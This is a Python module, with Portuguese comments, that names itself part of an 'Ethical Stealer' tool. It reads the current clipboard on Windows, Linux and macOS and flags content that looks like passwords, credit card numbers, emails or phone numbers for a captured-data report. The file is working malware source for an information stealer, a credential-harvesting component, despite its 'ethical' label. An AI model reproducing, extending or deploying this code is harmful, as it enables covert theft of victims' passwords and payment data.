"""
Ethical Stealer - Coletor de Área de Transferência
====================================================
Coleta conteúdo atual da área de transferência.
"""

import platform
from typing import Dict, Any
from datetime import datetime


class ClipboardCollector:
    """Coleta conteúdo da área de transferência."""
    
    def __init__(self):
        self.data = {}
        self.os_type = platform.system().lower()
    
    def collect(self) -> Dict[str, Any]:
        """Obtém conteúdo atual da área de transferência."""
        self.data = {
            "timestamp": datetime.now().isoformat(),
            "content": self._get_clipboard(),
            "content_type": "text",
            "length": 0
        }
        
        if self.data["content"]:
            self.data["length"] = len(self.data["content"])
        
        return self.data
    
    def _get_clipboard(self) -> str:
        """Obtém conteúdo da área de transferência baseado no SO."""
        content = ""
        
        try:
            import pyperclip
            content = pyperclip.paste()
            return content if content else ""
        except ImportError:
            pass
        except:
            pass
        
        if self.os_type == "windows":
            try:
                import ctypes
                from ctypes import wintypes
                
                CF_UNICODETEXT = 13
                
                user32 = ctypes.windll.user32
                kernel32 = ctypes.windll.kernel32
                
                user32.OpenClipboard(0)
                try:
                    if user32.IsClipboardFormatAvailable(CF_UNICODETEXT):
                        data = user32.GetClipboardData(CF_UNICODETEXT)
                        if data:
                            kernel32.GlobalLock.restype = ctypes.c_void_p
                            data_locked = kernel32.GlobalLock(data)
                            if data_locked:
                                content = ctypes.wstring_at(data_locked)
                                kernel32.GlobalUnlock(data)
                finally:
                    user32.CloseClipboard()
            except:
                pass
        
        elif self.os_type == "linux":
            try:
                import subprocess
                result = subprocess.run(
                    ["xclip", "-selection", "clipboard", "-o"],
                    capture_output=True, text=True, timeout=5
                )
                if result.returncode == 0:
                    content = result.stdout
            except:
                try:
                    import subprocess
                    result = subprocess.run(
                        ["xsel", "--clipboard", "--output"],
                        capture_output=True, text=True, timeout=5
                    )
                    if result.returncode == 0:
                        content = result.stdout
                except:
                    pass
        
        elif self.os_type == "darwin":
            try:
                import subprocess
                result = subprocess.run(
                    ["pbpaste"],
                    capture_output=True, text=True, timeout=5
                )
                if result.returncode == 0:
                    content = result.stdout
            except:
                pass
        
        return content if content else ""
    
    def contains_sensitive(self) -> Dict[str, bool]:
        """Verifica se a área de transferência contém dados potencialmente sensíveis."""
        if not self.data.get('content'):
            return {}
        
        content = self.data['content'].lower()
        
        checks = {
            "email": '@' in content and '.' in content,
            "url": any(x in content for x in ['http://', 'https://', 'www.']),
            "potential_password": len(self.data['content']) > 6 and len(self.data['content']) < 50 and ' ' not in self.data['content'],
            "credit_card_pattern": any(c.isdigit() for c in content) and len([c for c in content if c.isdigit()]) >= 13,
            "phone_pattern": sum(c.isdigit() for c in content) >= 10,
        }
        
        return {k: v for k, v in checks.items() if v}
    
    def to_text(self) -> str:
        """Converte dados coletados para texto formatado."""
        if not self.data:
            self.collect()
        
        lines = [
            "=" * 50,
            "CONTEÚDO DA ÁREA DE TRANSFERÊNCIA",
            "=" * 50,
            f"Coletado em: {self.data['timestamp']}",
            f"Tamanho do Conteúdo: {self.data['length']} caracteres",
            ""
        ]
        
        if self.data['content']:
            content = self.data['content']
            if len(content) > 2000:
                content = content[:2000] + "\n... [truncado]"
            
            lines.extend([
                "--- Conteúdo ---",
                content,
                ""
            ])
            
            sensitive = self.contains_sensitive()
            if sensitive:
                lines.extend([
                    "--- Indicadores de Dados Sensíveis ---",
                    *[f"  • {k.replace('_', ' ').title()}: Detectado" for k in sensitive.keys()],
                    ""
                ])
        else:
            lines.append("Área de transferência está vazia.")
        
        lines.append("")
        return "\n".join(lines)


def collect_clipboard() -> ClipboardCollector:
    """Função auxiliar para coletar área de transferência."""
    collector = ClipboardCollector()
    collector.collect()
    return collector
